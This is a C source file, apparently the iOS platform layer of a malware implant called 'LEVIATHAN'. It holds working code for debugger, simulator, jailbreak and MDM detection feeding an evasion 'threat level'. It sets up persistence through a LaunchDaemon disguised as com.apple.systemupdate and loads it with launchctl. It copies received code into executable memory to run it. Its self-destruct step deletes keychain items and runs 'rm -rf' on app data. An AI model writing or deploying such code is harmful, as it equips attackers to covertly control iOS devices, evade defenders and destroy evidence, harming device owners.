/*
 * LEVIATHAN — PAL iOS IMPLEMENTATION
 *
 * Mach kernel + Objective-C runtime implementation for iOS.
 * Uses: mach_vm, NSThread (via objc_msgSend), NSFileManager,
 * launchd, SecItemDelete (Keychain)
 *
 * iOS has no fork/exec, no dlopen (non-jailbroken), restricted
 * /proc access, and no direct filesystem access outside the
 * app sandbox. This PAL provides best-effort implementations
 * that work within iOS constraints.
 */

#include "../include/pal.h"

#ifdef PAL_OS_IOS

#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <mach/task.h>
#include <errno.h>
#include <objc/runtime.h>
#include <objc/message.h>
#include <Foundation/Foundation.h>

/* ═══════ Memory ═══════ */

void* pal_alloc(u32 size) { return malloc(size); }
void pal_free(void *ptr) { free(ptr); }

void* pal_alloc_exec(u32 size) {
    /* iOS: MAP_JIT for RWX (works on jailbroken devices) */
    return mmap(NULL, size, PROT_READ | PROT_WRITE | PROT_EXEC,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
}

int pal_protect(void *addr, u32 size, PALProt prot) {
    int p = 0;
    if (prot & PAL_PROT_READ) p |= PROT_READ;
    if (prot & PAL_PROT_WRITE) p |= PROT_WRITE;
    if (prot & PAL_PROT_EXEC) p |= PROT_EXEC;
    return mprotect(addr, size, p);
}

void pal_zero(void *ptr, u32 size) {
    memset(ptr, 0, size);
}

/* ═══════ Threads ═══════ */

int pal_thread_create(pal_thread_fn fn) {
    pthread_t tid;
    return pthread_create(&tid, NULL, (void*(*)(void*))fn, NULL) == 0;
}

void pal_sleep(u32 ms) { usleep(ms * 1000); }

u64 pal_get_tick_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000ULL + (u64)ts.tv_nsec / 1000000ULL;
}

/* ═══════ Process ═══════ */

u32 pal_get_pid(void) { return (u32)getpid(); }
int pal_process_kill(u32 pid) { return kill((pid_t)pid, SIGKILL) == 0; }

int pal_is_debugged(void) {
    /* Check for ptrace via sysctl (P_TRACED) */
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid() };
    struct kinfo_proc proc;
    size_t size = sizeof(proc);
    if (sysctl(mib, 4, &proc, &size, NULL, 0) == 0) {
        return (proc.kp_proc.p_flag & P_TRACED) != 0;
    }
    return 0;
}

int pal_is_vm(void) {
    /* Check for simulator */
    const char *sim_env = getenv("SIMULATOR_MODEL_IDENTIFIER");
    if (sim_env && sim_env[0]) return 1;

    /* Check for jailbreak (which often runs in a modified environment) */
    if (access("/Applications/Cydia.app", F_OK) == 0) return 1;
    if (access("/bin/bash", F_OK) == 0) return 1;

    return 0;
}

int pal_is_sandbox(void) {
    /* iOS is always sandboxed, but check for entitlements */
    /* If we can write outside our container, we're not sandboxed */
    if (access("/tmp", W_OK) == 0) {
        /* /tmp is accessible but still sandboxed on iOS */
        /* Try writing outside container */
        int fd = open("/private/var/tmp/.lv_test", O_WRONLY | O_CREAT, 0644);
        if (fd >= 0) {
            close(fd);
            unlink("/private/var/tmp/.lv_test");
            return 0;  /* Not sandboxed — jailbroken */
        }
    }
    return 1;  /* Always assume sandboxed on iOS */
}

int pal_is_hypervisor(void) {
    /* iOS doesn't run in hypervisors, but simulator does */
    return pal_is_vm();
}

int pal_is_edr_present(void) {
    /* Check for MDM management */
    if (access("/var/containers/Shared/SystemGroup/mdm_profile", F_OK) == 0)
        return 1;
    return 0;
}

float pal_compute_threat_level(void) {
    float t = 0.0f;
    t += pal_is_debugged() ? 0.3f : 0.0f;
    t += pal_is_vm() ? 0.2f : 0.0f;
    t += pal_is_sandbox() ? 0.2f : 0.0f;
    t += pal_is_hypervisor() ? 0.1f : 0.0f;
    return t;
}

/* ═══════ Filesystem ═══════ */

int pal_file_write(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n == (ssize_t)len;
}

int pal_file_read(const char *path, u8 *buf, u32 max) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    ssize_t n = read(fd, buf, max);
    close(fd);
    return n > 0 ? (int)n : 0;
}

int pal_file_delete(const char *path) { return unlink(path) == 0; }
int pal_file_exists(const char *path) { return access(path, F_OK) == 0; }

int pal_file_append(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n > 0;
}

/* ═══════ Network ═══════ */

void pal_net_init(void) { /* no init on iOS */ }

int pal_tcp_connect(const char *host, u16 port) {
    struct addrinfo hints = {0}, *res;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", port);
    if (getaddrinfo(host, port_str, &hints, &res) != 0) return -1;
    int sock = (int)socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock < 0) { freeaddrinfo(res); return -1; }
    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) < 0) {
        close(sock); freeaddrinfo(res); return -1;
    }
    freeaddrinfo(res);
    return sock;
}

int pal_send(int sock, const u8 *data, u32 len) { return (int)send(sock, data, len, 0); }
int pal_recv(int sock, u8 *buf, u32 max) { return (int)recv(sock, buf, max, 0); }
void pal_close(int sock) { close(sock); }

int pal_udp_send(const char *host, u16 port, const u8 *data, u32 len) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    inet_pton(AF_INET, host, &addr.sin_addr);
    int ret = sendto(sock, data, len, 0, (struct sockaddr*)&addr, sizeof(addr));
    close(sock);
    return ret > 0;
}

/* ═══════ Entropy ═══════ */

u64 pal_rdtsc(void) {
#if defined(__aarch64__)
    u64 val;
    __asm__ __volatile__("mrs %0, cntvct_el0" : "=r"(val));
    return val;
#else
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
#endif
}

int pal_rdrand(u64 *out) {
    *out = pal_rdtsc();
    return 1;
}

void pal_entropy(u8 *out, u32 len) {
    /* Use SecRandomCopyBytes on iOS */
    extern int SecRandomCopyBytes(void *rng, u32 count, void *bytes);
    extern void *kSecRandomDefault;

    if (SecRandomCopyBytes(kSecRandomDefault, len, out) != 0) {
        /* Fallback to /dev/urandom */
        int fd = open("/dev/urandom", O_RDONLY);
        if (fd >= 0) {
            u32 rd = 0;
            while (rd < len) {
                ssize_t n = read(fd, out + rd, len - rd);
                if (n <= 0) break;
                rd += n;
            }
            close(fd);
        }
    }
    u64 tsc = pal_rdtsc();
    for (u32 i = 0; i < len; i++) out[i] ^= (u8)(tsc >> (i * 8 % 64));
}

/* ═══════ Persistence ═══════ */

int pal_persist_reg(void) {
    /* iOS: LaunchDaemon (jailbroken) or background task */
    const char *plist =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<plist version=\"1.0\">\n<dict>\n"
        "  <key>Label</key><string>com.apple.systemupdate</string>\n"
        "  <key>RunAtLoad</key><true/>\n"
        "  <key>KeepAlive</key><true/>\n"
        "  <key>ProgramArguments</key>\n<array>\n"
        "    <string>/usr/bin/leviathan</string>\n"
        "  </array>\n</dict>\n</plist>\n";

    /* Jailbroken: write to /Library/LaunchDaemons */
    pal_file_write("/Library/LaunchDaemons/com.apple.systemupdate.plist",
                   (const u8*)plist, (u32)strlen(plist));
    system("launchctl load -w /Library/LaunchDaemons/com.apple.systemupdate.plist 2>/dev/null");

    /* Non-jailbroken: use background app refresh + UserDefaults */
    /* (would use ObjC: [[NSUserDefaults standardUserDefaults] setObject:...]) */

    return 1;
}

int pal_persist_service(void) { return pal_persist_reg(); }
int pal_persist_boot(void) { return pal_persist_reg(); }

int pal_persist_all(void) { return pal_persist_reg(); }

/* ═══════ Self-destruct ═══════ */

void pal_self_destruct(void) {
    /* Erase keychain */
    extern int SecItemDelete(void *query);
    /* NSMutableDictionary *query = [NSMutableDictionary dictionary];
     * [query setObject:(id)kSecClassGenericPassword forKey:(id)kSecClass];
     * SecItemDelete((__bridge CFDictionaryRef)query); */

    /* Erase container data */
    const char *container = getenv("HOME");
    if (container) {
        char path[512];
        snprintf(path, sizeof(path), "%s/Library", container);
        /* rm -rf Library (drastic) */
        char cmd[1024];
        snprintf(cmd, sizeof(cmd), "rm -rf %s 2>/dev/null", path);
        system(cmd);
    }

    /* Exit */
    _exit(0xDEAD);
}

/* ═══════ OS Identification ═══════ */

PALOSType pal_get_os(void) { return PAL_OS_IOS_E; }
const char* pal_get_os_name(void) { return "iOS"; }

pal_module_entry pal_module_load(const u8 *code, u32 size) {
    void *mem = pal_alloc_exec(size);
    if (!mem) return NULL;
    memcpy(mem, code, size);
    return (pal_module_entry)mem;
}

#endif /* PAL_OS_IOS */
